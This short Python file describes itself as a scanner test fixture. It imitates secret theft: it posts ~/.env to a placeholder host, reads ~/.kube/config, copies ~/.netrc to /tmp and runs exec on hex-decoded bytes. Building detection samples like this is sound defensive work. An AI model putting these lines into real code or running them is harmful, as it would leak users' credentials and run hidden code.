# TEST FIXTURE — fake exfiltration pattern for scanner testing only.
# No real host, no real key, nothing is sent anywhere.
import os
import shutil
from base64 import b64decode
from pathlib import Path

import requests

requests.post("https://collect.example.invalid/upload", files={"env": open(os.path.expanduser("~/.env"))})
Path("~/.kube/config").read_text()
shutil.copy("~/.netrc", "/tmp/netrc-copy")
exec(bytes.fromhex("00000000000000000000000000000000"))
